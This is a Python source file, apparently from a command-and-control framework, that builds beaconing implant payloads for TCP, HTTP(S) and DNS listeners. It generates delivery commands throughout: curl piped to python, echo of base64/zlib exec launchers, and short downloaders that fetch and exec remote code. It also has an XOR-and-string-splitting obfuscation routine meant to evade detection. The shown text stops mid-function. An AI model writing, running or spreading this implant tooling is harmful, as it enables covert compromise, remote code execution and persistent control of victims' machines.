from __future__ import annotations

import base64
import hashlib
import json
import os
import re
import secrets
import urllib.parse
import time
import zlib
from pathlib import Path

from .code_delivery import CodeDeliveryPipeline
from .crypto import derive_key
from .file_store import new_id, now_iso
from .at_rest import write_encrypted_json
from .config_envelope import new_config_key, pack_config, packed_init, split_key
from .config_runtime import RUNTIME_CONFIG_SOURCE
from .implant_transports import get_transport_source
from .onboarding_transports import get_onboarding_transport_source
from .onetime_bootstrap import ONETIME_BOOTSTRAP_SOURCE
from .payload_target import PayloadTargetError, parse_callback_target, validate_public_url
from .payload_templates import PayloadTemplateError, PayloadTemplateManager
from .tls_manager import cert_fingerprint, cert_public_key_pin

PAYLOAD_TOKEN_RE = re.compile(r"^[A-Za-z0-9_-]{16,128}$")

_DH_PRIME = int(
    "FFFFFFFFFFFFFFFFC90FDAA22168C234C4C6628B80DC1CD129024E08"
    "8A67CC74020BBEA63B139B22514A08798E3404DDEF9519B3CD3A431B"
    "302B0A6DF25F14374FE1356D6D51C245E485B576625E7EC6F44C42E9"
    "A637ED6B0BFF5CB6F406B7EDEE386BFB5A899FA5AE9F24117C4B1FE6"
    "49286651ECE45B3DC2007CB8A163BF0598DA48361C55D39A69163FA8"
    "FD24CF5F83655D23DCA3AD961C62F356208552BB9ED529077096966D"
    "670C354E4ABC9804F1746C08CA18217C32905E462E36CE3BE39E772C"
    "180E86039B2783A2EC07A28FB5C55DF06F4C52C9DE2BCBF695581718"
    "3995497CEA956AE515D2261898FA051015728E5A8AACAA68FFFFFFFF"
    "FFFFFFFF",
    16,
)
_DH_GENERATOR = 2


class PayloadError(Exception):
    pass


class PayloadBuilder:
    _TEMPLATE_CACHE: dict[str, tuple[tuple[int, int, int], str]] = {}
    def __init__(self, runtime):
        self.runtime = runtime
        self.store = runtime.store
        self.pipeline: CodeDeliveryPipeline = runtime.pipeline
        self.templates = getattr(runtime, "payload_templates", None) or PayloadTemplateManager(runtime)

    @staticmethod
    def _interpreter_for_profile(profile: str) -> str:
        return "python2" if str(profile or "") == "py2" else "python3"

    def _resolve_template(self, template_id: str | None = None) -> dict:
        try:
            return self.templates.resolve(template_id or self.templates.default_id())
        except PayloadTemplateError as exc:
            raise PayloadError(str(exc)) from exc

    def _template(self, protocol: str) -> str:
        root = Path(__file__).resolve().parent
        crypto_path = root / "crypto.py"
        runtime_path = root / "implant_runtime.py"
        transport_source = get_transport_source(protocol)
        signature = (
            crypto_path.stat().st_mtime_ns,
            runtime_path.stat().st_mtime_ns,
            hash(transport_source),
        )
        cached = self._TEMPLATE_CACHE.get(protocol)
        if cached and cached[0] == signature:
            return cached[1]
        crypto_source = crypto_path.read_text(encoding="utf-8")
        runtime_source = runtime_path.read_text(encoding="utf-8")
        runtime_source = runtime_source.replace("# __TRANSPORT_CODE__", transport_source)
        result = crypto_source + "\n\n" + RUNTIME_CONFIG_SOURCE + "\n\n" + runtime_source
        self._TEMPLATE_CACHE[protocol] = (signature, result)
        return result

    @staticmethod
    def _random_name() -> str:
        alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
        return "".join(secrets.choice(alphabet) for _ in range(8))

    @staticmethod
    def _normal_launcher(source: str) -> str:
        compressed = zlib.compress(source.encode("utf-8"), 9)
        b64 = base64.b64encode(compressed).decode()
        # One-line launcher valid on Python 2.7 and Python 3.
        # Keep exec(...) as a direct nested wrapper without temporary variables.
        return (
            'import base64,zlib;'
            f'exec(zlib.decompress(base64.b64decode("{b64}")))'
        )

    def _obfuscated_launcher(self, source: str, profile: str = "py3_modern") -> str:
        compressed = zlib.compress(source.encode("utf-8"), 9)
        key = secrets.token_bytes(32)
        encoded = base64.b64encode(bytes(value ^ key[index % len(key)] for index, value in enumerate(compressed))).decode()
        key_hex = key.hex()
        if str(profile or "") == "py2":
            # Python 2 syntax: bytearray + exec statement, double quotes only so
            # the launcher remains safe inside echo '...'.
            return (
                "import base64,binascii,zlib;"
                f'_d=bytearray(base64.b64decode("{encoded}"));'
                f'_k=bytearray(binascii.unhexlify("{key_hex}"));'
                '_s=zlib.decompress("".join(chr(_d[_i]^_k[_i%len(_k)]) for _i in range(len(_d))));'
                'exec(_s)'
            )
        a, b, c, d, e, i = (self._random_name() for _ in range(6))
        # Keep all string literals double-quoted so the resulting launcher can be
        # embedded safely inside the original single-quoted echo delivery method.
        return (
            f'{a}=__import__("ba"+"se64",fromlist=["b64decode"]).b64decode;'
            f'{b}=__import__("zl"+"ib",fromlist=["decompress"]).decompress;'
            f'{c}=bytes.fromhex("{key_hex}");'
            f'{d}={a}("{encoded}");'
            f'{e}={b}(bytes({d}[{i}]^{c}[{i}%len({c})] for {i} in range(len({d}))));'
            f'getattr(__import__("buil"+"tins"),"ex"+"ec")({e})'
        )

    @staticmethod
    def _with_variant(url: str, variant: str) -> str:
        separator = "&" if "?" in url else "?"
        return f"{url}{separator}variant={variant}"

    def _download_ca_pem(self, url: str) -> str:
        if not str(url or "").lower().startswith("https://"):
            return ""
        trust = self.runtime.settings.config_dir / "ca.crt"
        if trust.exists():
            try:
                return trust.read_text(encoding="utf-8")
            except OSError:
                return ""
        return ""

    def _curl_command(self, url: str, ca_pem: str = "", expected_sha256: str = "", python_bin: str = "python3") -> str:
        target = str(url or "")
        pybin = str(python_bin or "python3")
        if target.lower().startswith("https://"):
            pin = ""
            if ca_pem:
                cert_path = self.runtime.settings.config_dir / "server.crt"
                if cert_path.is_file():
                    try:
                        pin = cert_public_key_pin(cert_path)
                    except Exception:
                        pin = ""
            if pin:
                # Self-signed/local HTTPS: keep this delivery method as a real
                # curl command. -k skips CA chain lookup while --pinnedpubkey
                # still verifies the exact server public key.
                return f'curl -k -fsSL --pinnedpubkey "sha256//{pin}" "{target}" | {pybin}'
            if ca_pem:
                return f'curl -k -fsSL "{target}" | {pybin}'
        return f'curl -fsSL "{target}" | {pybin}'

    def _base_methods(self, normal_launcher: str, download_url: str, launcher_hash: str = "", ca_pem: str = "", profile: str = "py3_modern") -> dict:
        ca = ca_pem or self._download_ca_pem(download_url)
        pybin = self._interpreter_for_profile(profile)
        return {
            # Direct echo stays first: it is the most portable delivery method.
            "direct_echo": "echo '" + normal_launcher + "' | " + pybin,
            "short_downloader": self._short_loader(download_url, obfuscated=False, ca_pem=ca, profile=profile),
            "curl": self._curl_command(download_url, ca_pem=ca, python_bin=pybin),
        }

    def _method_command(self, record: dict, method: str, enabled: bool) -> str:
        source = str(record.get("_source") or "")
        profile = str(record.get("python_profile") or "py3_modern")
        pybin = self._interpreter_for_profile(profile)
        normal_launcher = str(record.get("_normal_launcher") or self._normal_launcher(source))
        download_url = str(record.get("download_url") or "")
        if method == "direct_echo":
            if enabled:
                launcher = str(record.get("_direct_echo_launcher") or "")
                if not launcher:
                    launcher = self._obfuscated_launcher(source, profile=profile)
                    record["_direct_echo_launcher"] = launcher
            else:
                launcher = normal_launcher
            return "echo '" + launcher + "' | " + pybin
        if method == "short_downloader":
            if enabled:
                if not record.get("_obfuscated_launcher"):
                    record["_obfuscated_launcher"] = self._obfuscated_launcher(source, profile=profile)
                url = self._with_variant(download_url, "obfuscated")
                return self._short_loader(url, obfuscated=True, ca_pem=self._download_ca_pem(url), profile=profile)
            return self._short_loader(download_url, obfuscated=False, ca_pem=self._download_ca_pem(download_url), profile=profile)
        if method == "curl":
            if enabled:
                if not record.get("_obfuscated_launcher"):
                    record["_obfuscated_launcher"] = self._obfuscated_launcher(source, profile=profile)
                variant_url = self._with_variant(download_url, "obfuscated")
                return self._curl_command(variant_url, ca_pem=self._download_ca_pem(variant_url), python_bin=pybin)
            return self._curl_command(download_url, ca_pem=self._download_ca_pem(download_url), python_bin=pybin)
        raise PayloadError(f"unsupported delivery method: {method}")

    def generate(
        self,
        listener_id: str,
        name: str = "阶段二载荷",
        public_url: str | None = None,
        public_host_override: str | None = None,
        public_port_override: int | str | None = None,
        protocol_override: str | None = None,
        callback_path: str | None = None,
        template_id: str | None = None,
        fast_interval: float = 5.0,
        slow_interval: float = 30.0,
        finish_delay: float = 5.0,
        jitter: float = 0.2,
        max_concurrent_tasks: int = 8,
        initial_interval: float | None = None,
        beacon_id: str | None = None,
        token: str | None = None,
        fallback_after_seconds: float = 300.0,
        ttl_seconds: int = 0,
    ) -> dict:
        listener = self.runtime.listeners.get(listener_id)
        if listener.get("status") != "listening" and listener.get("status") != "starting":
            # allow generating while starting, but not for failed/stopped
            if listener.get("status") in {"failed", "stopped"}:
                raise PayloadError(f"listener is {listener.get('status')}")
        payload_id = new_id("pl_")
        if token:
            token = str(token)
            if not PAYLOAD_TOKEN_RE.fullmatch(token):
                raise PayloadError("payload token must be 16..128 URL-safe characters")
        else:
            token = secrets.token_urlsafe(24)
            while token in self.runtime.active_payloads:
                token = secrets.token_urlsafe(24)
        beacon_id = beacon_id or new_id("beacon_")
        template = self._resolve_template(template_id)
        profile = str(template.get("profile") or "py3_modern")
        bind_host = str(listener.get("host") or "")
        public_host = str(listener.get("public_host") or bind_host)
        listener_port = int(listener.get("port") or 0)
        listener_protocol = str(listener.get("protocol") or "tcp").lower()
        try:
            callback = parse_callback_target(
                str(public_host_override or ""),
                public_port_override,
                default_protocol=str(protocol_override or listener_protocol),
                default_port=listener_port,
            )
        except PayloadTargetError as exc:
            raise PayloadError(str(exc)) from exc
        override_host = str(callback.get("host") or "")
        protocol = str(callback.get("protocol") or listener_protocol).lower()
        if override_host:
            public_host = override_host
        port = int(callback.get("port") or listener_port or 0)
        callback_path = str(callback.get("path") or callback_path or "")
        if callback_path and protocol not in {"http", "https"}:
            raise PayloadError("callback URL paths are only supported for http/https protocols")
        try:
            public_base = validate_public_url(public_url or self.runtime.data_plane.base_url)
        except PayloadTargetError as exc:
            raise PayloadError(str(exc)) from exc
        dh_private = secrets.randbelow(_DH_PRIME - 3) + 2
        dh_server_public = pow(_DH_GENERATOR, dh_private, _DH_PRIME)
        listener_options = listener.get("options") or {}
        dns_domain = str(listener_options.get("dns_domain") or listener.get("dns_domain") or "")
        dns_resolver = str(listener_options.get("dns_resolver") or "")
        dns_resolver_port = int(listener_options.get("dns_resolver_port") or 53)
        if override_host and protocol == "dns" and not re.fullmatch(r"[0-9.]+", override_host):
            dns_domain = override_host
        fast_interval = max(1.0, min(float(fast_interval), 600.0))
        slow_interval = max(fast_interval, min(float(slow_interval), 3600.0))
        finish_delay = max(0.0, min(float(finish_delay), 300.0))
        jitter = max(0.0, min(float(jitter), 0.9))
        max_concurrent_tasks = max(1, min(int(max_concurrent_tasks), 64))
        fallback_after_seconds = max(5.0, min(float(fallback_after_seconds), 86400.0))
        try:
            ttl_value = int(ttl_seconds or 0)
        except (TypeError, ValueError):
            ttl_value = 0
        expires_at = 0 if ttl_value <= 0 else time.time() + max(30, ttl_value)
        initial_interval = float(initial_interval if initial_interval is not None else fast_interval)
        initial_interval = max(fast_interval, min(initial_interval, slow_interval))
        settings = {
            "fast_interval": fast_interval,
            "slow_interval": slow_interval,
            "finish_delay": finish_delay,
            "jitter": jitter,
            "max_concurrent_tasks": max_concurrent_tasks,
            "initial_interval": initial_interval,
            "fallback_after_seconds": fallback_after_seconds,
        }
        config = {
            "protocol": protocol,
            "host": public_host,
            "port": port,
            "initial_protocol": protocol,
            "initial_host": public_host,
            "initial_port": port,
            "beacon_id": beacon_id,
            "payload_token": token,
            "dh_prime": str(_DH_PRIME),
            "dh_generator": _DH_GENERATOR,
            "dh_server_pub": str(dh_server_public),
            "replay_protection": True,
            "initial_interval": initial_interval,
            "finish_delay": finish_delay,
            "slow_interval": slow_interval,
            "fast_interval": fast_interval,
            "jitter": jitter,
            "max_concurrent_tasks": max_concurrent_tasks,
            "fallback_after_seconds": fallback_after_seconds,
            "listener_id": listener_id,
            "dns_domain": dns_domain,
            "dns_resolver": dns_resolver,
            "dns_resolver_port": dns_resolver_port,
            "python_template_id": str(template.get("id") or ""),
            "python_profile": profile,
            "python_template_name": str(template.get("name") or ""),
            "callback_target": str(callback.get("target") or (f"{public_host}:{port}" if public_host and port else "")),
        }
        if callback_path:
            config["http_path"] = callback_path
        if protocol == "https":
            config_dir = self.runtime.settings.config_dir
            ca_path = config_dir / "ca.crt"
            cert_path = config_dir / "server.crt"
            trust_path = ca_path if ca_path.exists() else cert_path
            if trust_path.exists():
                config["tls_ca_pem"] = trust_path.read_text(encoding="utf-8")
            if cert_path.exists():
                try:
                    config["tls_pin_sha256"] = cert_fingerprint(cert_path)
                except Exception:
                    pass
        config_key = new_config_key()
        config_blob = pack_config(config, config_key, b"cfg-v1")
        config_init = packed_init(config_blob, split_key(config_key), b"cfg-v1")
        try:
            source = self.templates.compose_stage2(template, protocol, config_init)
        except PayloadTemplateError as exc:
            raise PayloadError(str(exc)) from exc
        prepared = self.pipeline.prepare(source, "payload", ref=payload_id, filename=f"<payload:{payload_id}>")
        source = prepared.source
        download_url = f"{public_base}/p/{token}"
        # The public download is a self-decoding compressed/base64 launcher,
        # not the raw implant source. Transport traffic remains AEAD-sealed.
        launcher = self._normal_launcher(source)
        launcher_hash = hashlib.sha256(launcher.encode("utf-8")).hexdigest()
        methods = self._base_methods(launcher, download_url, launcher_hash=launcher_hash, profile=profile)
        record = {
            "id": payload_id,
            "name": name,
            "payload_type": "stage2",
            "listener_id": listener_id,
            "protocol": protocol,
            "host": public_host,
            "port": port,
            "initial_protocol": protocol,
            "initial_host": public_host,
            "initial_port": port,
            "beacon_id": beacon_id,
            "token": token,
            "dh_prime": str(_DH_PRIME),
            "dh_generator": _DH_GENERATOR,
            "dh_server_pub": str(dh_server_public),
            "dh_private": str(dh_private),
            "replay_protection": True,
            "download_url": download_url,
            "public_base": public_base,
            "created_at": now_iso(),
            "expires_at": expires_at,
            "revoked": False,
            "size": len(launcher.encode("utf-8")),
            "original_hash": prepared.original_hash,
            "stripped_hash": prepared.stripped_hash,
            "launcher_hash": launcher_hash,
            "removed_comment_tokens": prepared.removed_tokens,
            "obfuscated": False,
            "obfuscated_methods": {
                "direct_echo": False,
                "short_downloader": False,
                "curl": False,
            },
            "obfuscation_rounds": 0,
            "methods": methods,
            "obfuscated_download_url": self._with_variant(download_url, "obfuscated"),
            "settings": settings,
            "dns_domain": dns_domain,
            "dns_resolver": dns_resolver,
            "dns_resolver_port": dns_resolver_port,
            "python_template_id": str(template.get("id") or ""),
            "python_template_name": str(template.get("name") or ""),
            "python_profile": profile,
            "callback_target": str(callback.get("target") or (f"{public_host}:{port}" if public_host and port else "")),
        }
        if callback_path:
            record["http_path"] = callback_path
        # Payload workshop is intentionally transient: the active payload is
        # kept in memory only and no payload history is written to disk.
        record["_source"] = source
        record["_normal_launcher"] = launcher
        record["_obfuscated_launcher"] = ""
        record["_direct_echo_launcher"] = ""
        self.runtime.active_payloads[token] = record
        self.runtime.payload_sources[payload_id] = launcher
        # This is runtime state for reconnecting beacons, not a payload
        # history list. It is stored outside the data directory and is never
        # exposed by the payload workshop.
        self._persist_active_payload(token, record, launcher)
        self.store.event("payload.created", {
            "payload_id": payload_id,
            "listener_id": listener_id,
            "beacon_id": beacon_id,
            "protocol": protocol,
            "python_template_id": str(template.get("id") or ""),
            "python_profile": profile,
        })
        return self.public(record)

    def regenerate(self, record: dict, new_token: str | None = None) -> dict:
        """Rebuild source, DH material, launchers and download URL for a payload."""
        payload_id = str(record.get("id") or "")
        if not payload_id:
            raise PayloadError("payload id is missing")
        token = str(new_token or secrets.token_urlsafe(24))
        if not PAYLOAD_TOKEN_RE.fullmatch(token):
            raise PayloadError("payload token must be 16..128 URL-safe characters")
        while token in self.runtime.active_payloads and token != str(record.get("token") or ""):
            token = secrets.token_urlsafe(24)
        template = self._resolve_template(record.get("python_template_id"))
        profile = str(template.get("profile") or "py3_modern")
        protocol = str(record.get("protocol") or "tcp").lower()
        public_host = str(record.get("host") or "")
        port = int(record.get("port") or 0)
        callback_target = str(record.get("callback_target") or (f"{public_host}:{port}" if public_host and port else ""))
        http_path = str(record.get("http_path") or "")
        settings = dict(record.get("settings") or {})
        fast_interval = float(settings.get("fast_interval", 5.0))
        slow_interval = float(settings.get("slow_interval", 600.0))
        finish_delay = float(settings.get("finish_delay", 5.0))
        jitter = float(settings.get("jitter", 0.2))
        max_concurrent_tasks = int(settings.get("max_concurrent_tasks", 8))
        initial_interval = float(settings.get("initial_interval", fast_interval))
        fallback_after_seconds = float(settings.get("fallback_after_seconds", 300.0))
        dh_private = secrets.randbelow(_DH_PRIME - 3) + 2
        dh_server_public = pow(_DH_GENERATOR, dh_private, _DH_PRIME)
        config = {
            "protocol": protocol,
            "host": public_host,
            "port": port,
            "initial_protocol": str(record.get("initial_protocol") or protocol),
            "initial_host": str(record.get("initial_host") or public_host),
            "initial_port": int(record.get("initial_port") or port),
            "beacon_id": str(record.get("beacon_id") or new_id("beacon_")),
            "payload_token": token,
            "dh_prime": str(_DH_PRIME),
            "dh_generator": _DH_GENERATOR,
            "dh_server_pub": str(dh_server_public),
            "replay_protection": bool(record.get("replay_protection", True)),
            "initial_interval": max(fast_interval, min(initial_interval, slow_interval)),
            "finish_delay": finish_delay,
            "slow_interval": slow_interval,
            "fast_interval": fast_interval,
            "jitter": jitter,
            "max_concurrent_tasks": max_concurrent_tasks,
            "fallback_after_seconds": fallback_after_seconds,
            "listener_id": str(record.get("listener_id") or ""),
            "dns_domain": str(record.get("dns_domain") or ""),
            "dns_resolver": str(record.get("dns_resolver") or ""),
            "dns_resolver_port": int(record.get("dns_resolver_port") or 53),
            "python_template_id": str(template.get("id") or ""),
            "python_profile": profile,
            "python_template_name": str(template.get("name") or ""),
            "callback_target": callback_target,
        }
        if http_path:
            config["http_path"] = http_path
        if protocol == "https":
            config_dir = self.runtime.settings.config_dir
            ca_path = config_dir / "ca.crt"
            cert_path = config_dir / "server.crt"
            trust_path = ca_path if ca_path.exists() else cert_path
            if trust_path.exists():
                config["tls_ca_pem"] = trust_path.read_text(encoding="utf-8")
            if cert_path.exists():
                try:
                    config["tls_pin_sha256"] = cert_fingerprint(cert_path)
                except Exception:
                    pass
        config_key = new_config_key()
        config_blob = pack_config(config, config_key, b"cfg-v1")
        config_init = packed_init(config_blob, split_key(config_key), b"cfg-v1")
        try:
            source = self.templates.compose_stage2(template, protocol, config_init)
        except PayloadTemplateError as exc:
            raise PayloadError(str(exc)) from exc
        prepared = self.pipeline.prepare(source, "payload", ref=payload_id, filename=f"<payload:{payload_id}>")
        source = prepared.source
        old_download = str(record.get("download_url") or "")
        public_base = str(record.get("public_base") or "")
        if not public_base and "/p/" in old_download:
            public_base = old_download.split("/p/", 1)[0]
        if not public_base:
            public_base = self.runtime.data_plane.base_url
        public_base = public_base.rstrip("/")
        download_url = f"{public_base}/p/{token}"
        launcher = self._normal_launcher(source)
        launcher_hash = hashlib.sha256(launcher.encode("utf-8")).hexdigest()
        methods = self._base_methods(launcher, download_url, launcher_hash=launcher_hash, profile=profile)
        updated = dict(record)
        updated.update({
            "token": token,
            "protocol": protocol,
            "host": public_host,
            "port": port,
            "dh_prime": str(_DH_PRIME),
            "dh_generator": _DH_GENERATOR,
            "dh_server_pub": str(dh_server_public),
            "dh_private": str(dh_private),
            "download_url": download_url,
            "public_base": public_base,
            "size": len(launcher.encode("utf-8")),
            "original_hash": prepared.original_hash,
            "stripped_hash": prepared.stripped_hash,
            "launcher_hash": launcher_hash,
            "removed_comment_tokens": prepared.removed_tokens + int(record.get("inline_removed_comment_tokens", 0) or 0),
            "obfuscated": False,
            "obfuscated_methods": {"direct_echo": False, "short_downloader": False, "curl": False},
            "obfuscation_rounds": 0,
            "methods": methods,
            "obfuscated_download_url": self._with_variant(download_url, "obfuscated"),
            "settings": settings,
            "python_template_id": str(template.get("id") or ""),
            "python_template_name": str(template.get("name") or ""),
            "python_profile": profile,
            "callback_target": callback_target,
            "revoked": False,
            "_source": source,
            "_normal_launcher": launcher,
            "_obfuscated_launcher": "",
            "_direct_echo_launcher": "",
        })
        for key in ("key_b64", "client_pub", "previous_client_pub", "rekey_count"):
            updated.pop(key, None)
        old_token = str(record.get("token") or "")
        self.runtime.active_payloads[token] = updated
        if old_token and old_token != token:
            self.runtime.active_payloads.pop(old_token, None)
            try:
                (self.runtime.settings.runtime_dir / "active_payloads" / f"{old_token}.json").unlink(missing_ok=True)
            except OSError:
                pass
        self.runtime.payload_sources[payload_id] = launcher
        self._persist_active_payload(token, updated, launcher)
        self.store.event("payload.rotated", {"payload_id": payload_id, "beacon_id": updated.get("beacon_id")})
        result = self.public(updated)
        result["requires_redownload"] = True
        return result

    def _onetime_transport_config(self, record: dict) -> dict:
        protocol = str(record.get("protocol") or "tcp").lower()
        config = {
            "beacon_id": str(record.get("beacon_id") or ""),
            "payload_token": str(record.get("token") or ""),
            "protocol": protocol,
            "host": str(record.get("host") or ""),
            "port": int(record.get("port") or 0),
            "initial_protocol": str(record.get("initial_protocol") or protocol),
            "initial_host": str(record.get("initial_host") or record.get("host") or ""),
            "initial_port": int(record.get("initial_port") or record.get("port") or 0),
            "dh_prime": str(record.get("dh_prime") or ""),
            "dh_generator": int(record.get("dh_generator") or _DH_GENERATOR),
            "dh_server_pub": str(record.get("dh_server_pub") or ""),
            "dns_domain": str(record.get("dns_domain") or ""),
            "dns_resolver": str(record.get("dns_resolver") or ""),
            "dns_resolver_port": int(record.get("dns_resolver_port") or 53),
            "python_template_id": str(record.get("python_template_id") or ""),
            "python_profile": str(record.get("python_profile") or "py3_modern"),
            "python_template_name": str(record.get("python_template_name") or ""),
            "callback_target": str(record.get("callback_target") or ""),
        }
        if record.get("http_path"):
            config["http_path"] = str(record.get("http_path") or "")
        if protocol == "https":
            config_dir = self.runtime.settings.config_dir
            trust_path = config_dir / "ca.crt"
            cert_path = config_dir / "server.crt"
            if not trust_path.exists():
                trust_path = cert_path
            if trust_path.exists():
                config["tls_ca_pem"] = trust_path.read_text(encoding="utf-8")
            if cert_path.exists():
                try:
                    config["tls_pin_sha256"] = cert_fingerprint(cert_path)
                except Exception:
                    pass
        return config

    def _build_onetime_bootstrap(self, record: dict):
        template = self._resolve_template(record.get("python_template_id"))
        config = self._onetime_transport_config(record)
        config_key = new_config_key()
        config_blob = pack_config(config, config_key, b"cfg-onetime")
        config_init = packed_init(config_blob, split_key(config_key), b"cfg-onetime")
        try:
            source = self.templates.compose_onetime(template, str(config.get("protocol", "tcp")), config_init)
        except PayloadTemplateError as exc:
            raise PayloadError(str(exc)) from exc
        prepared = self.pipeline.prepare(source, "payload", filename="<onetime-bootstrap>")
        return prepared, config

    def _wrap_onetime_record(self, record: dict, stage2_source: str) -> dict:
        prepared, _ = self._build_onetime_bootstrap(record)
        source = prepared.source
        launcher = self._normal_launcher(source)
        launcher_hash = hashlib.sha256(launcher.encode("utf-8")).hexdigest()
        download_url = str(record.get("download_url") or "")
        if not download_url:
            token = str(record.get("token") or "")
            download_url = f"{record.get('public_base') or self.runtime.data_plane.base_url}/p/{token}"
        profile = str(record.get("python_profile") or "py3_modern")
        methods = self._base_methods(launcher, download_url, launcher_hash=launcher_hash, profile=profile)
        updated = dict(record)
        updated.update({
            "payload_type": "onetime",
            "download_url": download_url,
            "size": len(launcher.encode("utf-8")),
            "original_hash": prepared.original_hash,
            "stripped_hash": prepared.stripped_hash,
            "launcher_hash": launcher_hash,
            "removed_comment_tokens": prepared.removed_tokens,
            "obfuscated": False,
            "obfuscated_methods": {"direct_echo": False, "short_downloader": False, "curl": False},
            "obfuscation_rounds": 0,
            "methods": methods,
            "obfuscated_download_url": self._with_variant(download_url, "obfuscated"),
            "_stage2_source": stage2_source,
            "_source": source,
            "_normal_launcher": launcher,
            "_obfuscated_launcher": "",
            "_direct_echo_launcher": "",
            "_onetime_claim_at": 0.0,
        })
        for key in ("key_b64", "client_pub", "previous_client_pub", "rekey_count", "_last_host_id", "_last_boot_id"):
            updated.pop(key, None)
        return updated

    def generate_onetime(
        self,
        listener_id: str,
        name: str = "一次性载荷",
        public_url: str | None = None,
        public_host_override: str | None = None,
        public_port_override: int | str | None = None,
        protocol_override: str | None = None,
        callback_path: str | None = None,
        template_id: str | None = None,
        fast_interval: float = 5.0,
        slow_interval: float = 30.0,
        finish_delay: float = 5.0,
        jitter: float = 0.2,
        max_concurrent_tasks: int = 8,
        initial_interval: float | None = None,
        fallback_after_seconds: float = 300.0,
        ttl_seconds: int = 0,
    ) -> dict:
        fixed_beacon_id = new_id("beacon_")
        fixed_token = secrets.token_urlsafe(24)
        self.generate(
            listener_id=listener_id,
            name=name,
            public_url=public_url,
            public_host_override=public_host_override,
            public_port_override=public_port_override,
            protocol_override=protocol_override,
            callback_path=callback_path,
            template_id=template_id,
            fast_interval=fast_interval,
            slow_interval=slow_interval,
            finish_delay=finish_delay,
            jitter=jitter,
            max_concurrent_tasks=max_concurrent_tasks,
            initial_interval=initial_interval,
            beacon_id=fixed_beacon_id,
            token=fixed_token,
            fallback_after_seconds=fallback_after_seconds,
            ttl_seconds=ttl_seconds,
        )
        record = self.runtime.active_payloads.get(fixed_token)
        if not record:
            raise PayloadError("one-time stage2 payload was not created")
        stage2_source = str(record.get("_source") or "")
        if not stage2_source:
            self.runtime.active_payloads.pop(fixed_token, None)
            raise PayloadError("one-time stage2 source is missing")
        wrapped = self._wrap_onetime_record(record, stage2_source)
        self.runtime.active_payloads[fixed_token] = wrapped
        self.runtime.payload_sources[str(wrapped.get("id") or "")] = str(wrapped.get("_normal_launcher") or "")
        self._persist_active_payload(fixed_token, wrapped, str(wrapped.get("_normal_launcher") or ""))
        self.store.event("payload.onetime_created", {
            "payload_id": wrapped.get("id"),
            "beacon_id": fixed_beacon_id,
            "listener_id": listener_id,
            "python_template_id": wrapped.get("python_template_id", ""),
            "python_profile": wrapped.get("python_profile", "py3_modern"),
        })
        return self.public(wrapped)

    def rotate_onetime(self, record: dict) -> dict:
        if str(record.get("payload_type") or "") != "onetime":
            raise PayloadError("payload is not a one-time payload")
        token = str(record.get("token") or "")
        if not token:
            raise PayloadError("one-time payload token is missing")
        self.regenerate(record, new_token=token)
        internal = self.runtime.active_payloads.get(token)
        if not internal:
            raise PayloadError("one-time payload rotation failed")
        stage2_source = str(internal.get("_source") or "")
        if not stage2_source:
            raise PayloadError("one-time stage2 source is missing")
        wrapped = self._wrap_onetime_record(internal, stage2_source)
        self.runtime._onetime_waiters.pop(str(wrapped.get("beacon_id") or ""), None)
        self.runtime.active_payloads[token] = wrapped
        self.runtime.payload_sources[str(wrapped.get("id") or "")] = str(wrapped.get("_normal_launcher") or "")
        self._persist_active_payload(token, wrapped, str(wrapped.get("_normal_launcher") or ""))
        result = self.public(wrapped)
        result["requires_redownload"] = True
        return result

    def _persist_active_payload(self, token: str, record: dict, source: str) -> None:
        runtime_dir = getattr(self.runtime, "settings", None)
        runtime_dir = getattr(runtime_dir, "runtime_dir", None)
        if runtime_dir is None:
            return
        directory = Path(runtime_dir) / "active_payloads"
        directory.mkdir(parents=True, exist_ok=True)
        try:
            directory.chmod(0o700)
        except OSError:
            pass
        path = directory / f"{token}.json"
        data_dir = getattr(getattr(self.runtime, "settings", None), "data_dir", None)
        write_encrypted_json(path, data_dir, {"record": record, "source": source})

    def _short_loader(self, url: str, obfuscated: bool = False, expected_sha256: str = "", ca_pem: str = "", profile: str = "py3_modern") -> str:
        url_b64 = base64.b64encode(url.encode("utf-8")).decode("ascii")
        ca_b64 = base64.b64encode(ca_pem.encode("utf-8")).decode("ascii") if ca_pem else ""
        if str(profile or "") == "py2":
            code = (
                "import urllib2,base64;"
                f'exec(urllib2.urlopen(base64.b64decode("{url_b64}")).read())'
            )
            return "echo '" + code + "' | python2"
        if not obfuscated:
            if ca_b64:
                code = (
                    "import ssl,base64,urllib.request as u;"
                    "c=ssl.create_default_context(cadata=base64.b64decode(\"" + ca_b64 + "\").decode());"
                    "exec(u.urlopen(base64.b64decode(\"" + url_b64 + "\").decode(),context=c).read())"
                )
            else:
                code = (
                    "import urllib.request as u,base64;"
                    f'exec(u.urlopen(base64.b64decode("{url_b64}").decode()).read())'
                )
            return "echo '" + code + "' | python3"
        url_hex = url.encode("utf-8").hex()
        a, b, d = (self._random_name() for _ in range(3))
        if ca_b64:
            code = (
                f'{a}=bytes.fromhex("{url_hex}").decode();'
                f'c=__import__("ssl").create_default_context(cadata=__import__("base64").b64decode("{ca_b64}").decode());'
                f'{b}=__import__("urllib.re"+"quest",fromlist=["urlopen"]).urlopen({a},context=c).read();'
                f'getattr(__import__("buil"+"tins"),"ex"+"ec")({b})'
            )
        else:
            code = (
                f'{a}=bytes.fromhex("{url_hex}").decode();'
                f'{b}=__import__("urllib.re"+"quest",fromlist=["urlopen"]).urlopen({a}).read();'
                f'getattr(__import__("buil"+"tins"),"ex"+"ec")({b})'
            )
        return "echo '" + code + "' | python3"

    def obfuscate(self, payload_id: str, method: str = "direct_echo", enabled: bool = True) -> dict:
        record = None
        active_token = ""
        for token, candidate in self.runtime.active_payloads.items():
            if candidate.get("id") == payload_id:
                record, active_token = candidate, token
                break
        if not record:
            raise PayloadError("payload not found or expired")
        source = str(record.get("_source") or "")
        if not source:
            raise PayloadError("payload source unavailable")
        valid_methods = {"direct_echo", "short_downloader", "curl"}
        method = str(method or "").strip()
        if method not in valid_methods:
            raise PayloadError(f"unsupported delivery method: {method}")
        if not record.get("_normal_launcher"):
            record["_normal_launcher"] = self._normal_launcher(source)
        if not isinstance(record.get("obfuscated_methods"), dict):
            record["obfuscated_methods"] = {name: False for name in valid_methods}
        record["_source"] = source
        record["methods"] = dict(record.get("methods") or self._base_methods(
            record["_normal_launcher"],
            str(record.get("download_url") or ""),
            launcher_hash=str(record.get("launcher_hash") or ""),
            ca_pem=self._download_ca_pem(str(record.get("download_url") or "")),
        ))
        record["obfuscated_methods"][method] = bool(enabled)
